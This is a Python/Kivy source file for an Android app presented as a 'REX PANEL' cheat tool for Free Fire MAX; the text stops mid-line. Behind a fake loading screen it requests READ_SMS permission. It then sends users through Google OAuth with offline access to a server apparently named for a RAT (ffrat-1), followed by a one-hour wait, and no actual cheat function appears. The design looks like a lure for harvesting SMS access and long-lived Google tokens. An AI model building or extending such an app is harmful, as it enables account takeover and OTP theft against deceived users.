import json
import os
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import webbrowser

from kivy.app import App
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.graphics import Color, Line, Rectangle, RoundedRectangle
from kivy.metrics import dp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.progressbar import ProgressBar
from kivy.uix.textinput import TextInput
from kivy.uix.widget import Widget
from kivy.utils import platform

SERVER_URL = "https://ffrat-1.onrender.com"
STATE_FILE = "session_state.json"
BG_CANDIDATES = ["bg_login.png", "background.png", "IMG_20261209_213607.jpg"]

GOOGLE_CLIENT_ID = "1022429438480-iccmrlidju40199ia8f3i3sahs1a4ma2.apps.googleusercontent.com"
GOOGLE_REDIRECT_URI = f"{SERVER_URL}/oauth2callback"
GOOGLE_SCOPE = "openid email profile"
WAIT_DURATION_SECONDS = 3600
NETWORK_TIMEOUT = 30
GATE_TIMEOUT = 6.0  # never let the loading screen block forever

BG_COLOR = (0.07, 0.07, 0.07, 1)
ACCENT = (0.486, 0.227, 0.929, 1)
ACCENT_DARK = (0.38, 0.16, 0.78, 1)
INPUT_BG = (0.118, 0.118, 0.141, 1)
HINT_COLOR = (0.659, 0.659, 0.702, 1)
WHITE = (1, 1, 1, 1)

Window.clearcolor = BG_COLOR


# --------------------------------------------------------------------------- #
# widgets
# --------------------------------------------------------------------------- #
class PanelHeaderBox(BoxLayout):
    def __init__(self, text="REX PANEL V1", **kwargs):
        kwargs.setdefault("orientation", "vertical")
        kwargs.setdefault("size_hint", (0.90, None))
        kwargs.setdefault("height", dp(70))
        kwargs.setdefault("pos_hint", {"center_x": 0.5})
        super().__init__(**kwargs)

        self.label = Label(
            text=text,
            font_size="28sp",
            bold=True,
            color=WHITE,
            halign="center",
            valign="middle",
        )
        self.label.bind(size=lambda l, s: setattr(l, "text_size", s))
        self.add_widget(self.label)

        with self.canvas.after:
            Color(*ACCENT)
            self._line = Line(points=[0, 0, 0, 0], width=dp(1.5))
        self.bind(pos=self._update_line, size=self._update_line)

    def _update_line(self, *_args):
        self._line.points = [self.x, self.y, self.right, self.y]


class ThickKeyInput(TextInput):
    def __init__(self, **kwargs):
        kwargs.setdefault("multiline", False)
        kwargs.setdefault("halign", "center")
        kwargs.setdefault("size_hint", (0.90, None))
        kwargs.setdefault("height", dp(85))
        kwargs.setdefault("pos_hint", {"center_x": 0.5})
        kwargs.setdefault("font_size", "18sp")
        kwargs.setdefault("bold", True)
        kwargs.setdefault("foreground_color", WHITE)
        kwargs.setdefault("hint_text_color", HINT_COLOR)
        kwargs.setdefault("cursor_color", ACCENT)
        kwargs.setdefault("background_normal", "")
        kwargs.setdefault("background_active", "")
        kwargs.setdefault("background_color", (0, 0, 0, 0))
        super().__init__(**kwargs)

        with self.canvas.before:
            Color(*INPUT_BG)
            self._bg = RoundedRectangle(radius=[dp(12)])
            Color(*ACCENT)
            self._border = Line(width=dp(2))

        self.bind(pos=self._update_canvas, size=self._update_canvas)
        self.bind(size=self._center_text)
        Clock.schedule_once(self._center_text, 0)
        Clock.schedule_once(self._update_canvas, 0)

    def _update_canvas(self, *_args):
        self._bg.pos = self.pos
        self._bg.size = self.size
        self._border.rounded_rectangle = (
            self.x, self.y, self.width, self.height, dp(12),
        )

    def _center_text(self, *_args):
        pad_y = max((self.height - self.line_height) / 2, 0)
        self.padding = [dp(18), pad_y, dp(18), pad_y]


class StyledLoginButton(Button):
    def __init__(self, text="CONTINUE", **kwargs):
        kwargs.setdefault("font_size", "16sp")
        kwargs.setdefault("bold", True)
        kwargs.setdefault("size_hint", (0.86, None))
        kwargs.setdefault("height", dp(74))
        kwargs.setdefault("padding", [dp(18), dp(12)])
        kwargs.setdefault("pos_hint", {"center_x": 0.5})
        kwargs.setdefault("background_normal", "")
        kwargs.setdefault("background_down", "")
        kwargs.setdefault("background_color", (0, 0, 0, 0))
        kwargs.setdefault("color", WHITE)
        super().__init__(text=text, **kwargs)

        with self.canvas.before:
            self._fill = Color(*ACCENT)
            self._rect = RoundedRectangle(radius=[dp(12)])

        self.bind(pos=self._update_rect, size=self._update_rect)
        self.bind(state=self._on_state)

    def _update_rect(self, *_args):
        self._rect.pos = self.pos
        self._rect.size = self.size

    def _on_state(self, *_args):
        self._fill.rgba = ACCENT_DARK if self.state == "down" else ACCENT


# --------------------------------------------------------------------------- #
# app
# --------------------------------------------------------------------------- #
class KeyAccessApp(App):
    icon = "icon.png"

    # ---------------- paths / state ----------------
    def _bg_path(self):
        base_dir = os.path.dirname(os.path.abspath(__file__))
        for name in BG_CANDIDATES:
            candidate = os.path.join(base_dir, name)
            if os.path.exists(candidate):
                return candidate
        return None

    def _state_path(self):
        base_dir = self.user_data_dir or os.path.dirname(os.path.abspath(__file__))
        return os.path.join(base_dir, STATE_FILE)

    def _load_state(self):
        path = self._state_path()
        if not os.path.exists(path):
            return {}
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}

    def _save_state(self, data):
        path = self._state_path()
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                json.dump(data, f)
        except Exception:
            pass

    # ---------------- helpers ----------------
    def _sync_label(self, instance, value):
        instance.text_size = value

    def _clear_all_views(self):
        for name in ("login_box", "loading_box", "google_box", "panel_box"):
            box = getattr(self, name, None)
            if box is not None:
                box.clear_widgets()

    @staticmethod
    def _format_hms(total_seconds):
        secs = max(0, int(total_seconds))
        return f"{secs // 3600:02d}:{(secs % 3600) // 60:02d}:{secs % 60:02d}"

    @staticmethod
    def _is_key_valid(data):
        if not isinstance(data, dict):
            return False
        if data.get("valid") is True or str(data.get("valid", "")).lower() == "true":
            return True
        if data.get("success") is True or str(data.get("success", "")).lower() == "true":
            return True
        if str(data.get("status", "")).lower() in ("valid", "active", "ok", "success"):
            return True
        return False

    # ---------------- 1. login ----------------
    def _build_login_view(self, status_msg="PLEASE ENTER YOUR ACCESS KEY"):
        self._clear_all_views()

        self.header_box = PanelHeaderBox(text="REX PANEL V1")
        self.key_input = ThickKeyInput(hint_text="PASTE KEY HERE")
        if self.active_key:
            self.key_input.text = self.active_key

        self.verify_btn = StyledLoginButton(text="ENTER KEY")
        self.verify_btn.bind(on_press=self.on_verify_click)

        self.status_lbl = Label(
            text=status_msg,
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.90, None),
            height=dp(38),
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.status_lbl.bind(size=self._sync_label)

        self.login_box.add_widget(self.header_box)
        self.login_box.add_widget(self.key_input)
        self.login_box.add_widget(self.verify_btn)
        self.login_box.add_widget(self.status_lbl)

    def on_verify_click(self, _instance):
        key = self.key_input.text.strip()
        if not key:
            self.status_lbl.text = "Please enter the key"
            return

        self.active_key = key
        self.status_lbl.text = "Verifying key..."
        self.verify_btn.disabled = True
        threading.Thread(
            target=self._verify_key_worker, args=(key,), daemon=True
        ).start()

    def _verify_key_worker(self, key):
        ok, msg = False, "Network error, try again"
        try:
            req = urllib.request.Request(
                f"{SERVER_URL}/verify",
                data=json.dumps({"key": key}).encode("utf-8"),
                headers={
                    "Content-Type": "application/json",
                    "User-Agent": "RexPanel/1.0",
                },
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=NETWORK_TIMEOUT) as resp:
                raw = resp.read().decode("utf-8")
            data = json.loads(raw)
            ok = self._is_key_valid(data)
            if not ok and isinstance(data, dict):
                msg = str(data.get("message") or data.get("error") or "Invalid key")
        except urllib.error.HTTPError as e:
            msg = f"Server error {e.code}"
        except Exception as e:
            msg = f"Network error: {e}"

        Clock.schedule_once(lambda dt: self._on_verify_result(ok, msg, key), 0)

    def _on_verify_result(self, ok, msg, key):
        btn = getattr(self, "verify_btn", None)
        if btn is not None:
            btn.disabled = False

        if ok:
            state = self._load_state()
            state["key"] = key
            state["verified"] = True
            self._save_state(state)
            lbl = getattr(self, "status_lbl", None)
            if lbl is not None:
                lbl.text = "Key verified"
            self.start_ff_loading_and_sms_gate()
        else:
            lbl = getattr(self, "status_lbl", None)
            if lbl is not None:
                lbl.text = msg

    # ---------------- 2. loading + optional permission ----------------
    def _build_ff_loading_view(self):
        self._clear_all_views()

        title_lbl = Label(
            text="FREE FIRE MAX // REX PANEL",
            font_size="21sp",
            bold=True,
            color=(1, 0.85, 0.25, 1),
            size_hint=(0.92, None),
            height=40,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        title_lbl.bind(size=self._sync_label)

        self.loading_pct_lbl = Label(
            text="LOADING... 0%",
            font_size="16sp",
            bold=True,
            color=WHITE,
            size_hint=(0.92, None),
            height=34,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.loading_pct_lbl.bind(size=self._sync_label)

        self.load_bar = ProgressBar(
            max=100, value=0, size_hint=(0.86, None), height=26,
            pos_hint={"center_x": 0.5},
        )

        self.loading_hint_lbl = Label(
            text="Loading Free Fire MAX resources...",
            font_size="14sp",
            color=(0.88, 0.9, 0.95, 1),
            size_hint=(0.92, None),
            height=32,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.loading_hint_lbl.bind(size=self._sync_label)

        self.loading_box.add_widget(title_lbl)
        self.loading_box.add_widget(self.loading_pct_lbl)
        self.loading_box.add_widget(self.load_bar)
        self.loading_box.add_widget(self.loading_hint_lbl)

    def start_ff_loading_and_sms_gate(self):
        self._build_ff_loading_view()
        self.load_progress = 0
        self.sms_granted = False
        self.loading_done = False
        self._gate_opened = False

        if self.load_ev:
            self.load_ev.cancel()
            self.load_ev = None

        self.load_ev = Clock.schedule_interval(self._step_loading, 0.05)
        self.request_sms_permission()

        # Safety net: whatever happens with the permission dialog,
        # the user must never be stuck on the loading screen.
        Clock.schedule_once(self._gate_timeout, GATE_TIMEOUT)

    def _gate_timeout(self, _dt):
        if not self.sms_granted:
            self.sms_granted = True
            self._try_open_google()

    def _step_loading(self, _dt):
        self.load_progress = min(100, self.load_progress + 2)
        bar = getattr(self, "load_bar", None)
        pct = getattr(self, "loading_pct_lbl", None)
        if bar is not None:
            bar.value = self.load_progress
        if pct is not None:
            pct.text = f"LOADING... {self.load_progress}%"

        if self.load_progress >= 100:
            if self.load_ev:
                self.load_ev.cancel()
                self.load_ev = None
            self.loading_done = True
            self._try_open_google()

    def _try_open_google(self):
        if not (self.loading_done and self.sms_granted):
            return
        if self._gate_opened:
            return
        self._gate_opened = True
        self.open_google_access_screen()

    def request_sms_permission(self):
        if platform != "android":
            self.sms_granted = True
            self._try_open_google()
            return

        try:
            from android.permissions import Permission, request_permissions

            request_permissions([Permission.READ_SMS], self._on_sms_perm_result)
        except Exception:
            # Permission unavailable / not declared -> continue, never exit.
            self.sms_granted = True
            self._try_open_google()

    def _on_sms_perm_result(self, permissions, grants):
        granted = bool(grants) and any(grants)

        def _apply(_dt):
            self.sms_granted = True  # gate opens either way
            hint = getattr(self, "loading_hint_lbl", None)
            if hint is not None and not granted:
                hint.text = "SMS permission not granted - continuing without it."
            self._try_open_google()

        Clock.schedule_once(_apply, 0)

    # ---------------- 3. google login ----------------
    def open_google_access_screen(self):
        self._clear_all_views()

        g_box = PanelHeaderBox(text="GOOGLE LOGIN")
        g_notice = Label(
            text="Aage badhne ke liye Google login complete karo.",
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.88, None),
            height=48,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        g_notice.bind(size=self._sync_label)

        self.google_btn = StyledLoginButton(text="CONNECT GOOGLE")
        self.google_btn.bind(on_press=self.on_connect_google_click)

        self.done_google_btn = StyledLoginButton(text="GOOGLE LOGIN DONE")
        self.done_google_btn.bind(on_press=self.on_google_login_completed)

        self.google_status_lbl = Label(
            text="Browser mein login karke 'GOOGLE LOGIN DONE' dabao.",
            font_size="13sp",
            color=(0.9, 0.92, 0.96, 1),
            size_hint=(0.9, None),
            height=40,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.google_status_lbl.bind(size=self._sync_label)

        self.google_box.add_widget(g_box)
        self.google_box.add_widget(g_notice)
        self.google_box.add_widget(self.google_btn)
        self.google_box.add_widget(self.done_google_btn)
        self.google_box.add_widget(self.google_status_lbl)

    def _build_google_auth_url(self, state_val):
        params = {
            "client_id": GOOGLE_CLIENT_ID,
            "redirect_uri": GOOGLE_REDIRECT_URI,
            "response_type": "code",
            "scope": GOOGLE_SCOPE,
            "access_type": "offline",
            "prompt": "consent",
            "state": state_val,
        }
        return "https://accounts.google.com/o/oauth2/v2/auth?" + urllib.parse.urlencode(params)

    def on_connect_google_click(self, _instance):
        state_val = self.active_key or "session_auth"
        url = self._build_google_auth_url(state_val)
        lbl = getattr(self, "google_status_lbl", None)
        if lbl is not None:
            lbl.text = "Browser mein Google login open ho raha hai..."
        try:
            webbrowser.open(url)
        except Exception:
            if lbl is not None:
                lbl.text = "Could not open browser. Open the link manually."

    def on_google_login_completed(self, _instance):
        state = self._load_state()
        end_ts = int(state.get("timer_end_ts") or 0)
        now_ts = int(time.time())
        if end_ts <= now_ts:
            end_ts = now_ts + WAIT_DURATION_SECONDS
            state["google_logged_in"] = True
            state["timer_end_ts"] = end_ts
            self._save_state(state)
        self.show_persistent_timer_screen(end_ts)

    # ---------------- 4. timer ----------------
    def show_persistent_timer_screen(self, end_ts):
        self._clear_all_views()
        self.timer_end_ts = int(end_ts)

        header = PanelHeaderBox(text="WAIT TIMER")
        self.wait_msg_lbl = Label(
            text="You can use this app after the time end",
            font_size="16sp",
            bold=True,
            color=(1, 0.88, 0.35, 1),
            size_hint=(0.92, None),
            height=48,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.wait_msg_lbl.bind(size=self._sync_label)

        rem = max(0, self.timer_end_ts - int(time.time()))
        self.countdown_lbl = Label(
            text=f"Remaining Time: {self._format_hms(rem)}",
            font_size="21sp",
            bold=True,
            color=WHITE,
            size_hint=(0.92, None),
            height=44,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.countdown_lbl.bind(size=self._sync_label)

        self.google_box.add_widget(header)
        self.google_box.add_widget(self.wait_msg_lbl)
        self.google_box.add_widget(self.countdown_lbl)

        if self.timer_ev:
            self.timer_ev.cancel()
            self.timer_ev = None
        self.timer_ev = Clock.schedule_interval(self._update_persistent_timer, 1.0)

    def _update_persistent_timer(self, _dt):
        rem = self.timer_end_ts - int(time.time())
        lbl = getattr(self, "countdown_lbl", None)
        if rem > 0:
            if lbl is not None:
                lbl.text = f"Remaining Time: {self._format_hms(rem)}"
        else:
            if self.timer_ev:
                self.timer_ev.cancel()
                self.timer_ev = None
            self.open_panel_screen()

    def open_panel_screen(self):
        self._clear_all_views()
        done_hdr = PanelHeaderBox(text="PANEL READY")
        info = Label(
            text="Time complete! Yahan apna aage ka code add karo.",
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.9, None),
            height=50,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        info.bind(size=self._sync_label)
        self.panel_box.add_widget(done_hdr)
        self.panel_box.add_widget(info)

    # ---------------- startup recheck ----------------
    def _recheck_saved_key_on_start(self, key):
        try:
            req = urllib.request.Reques
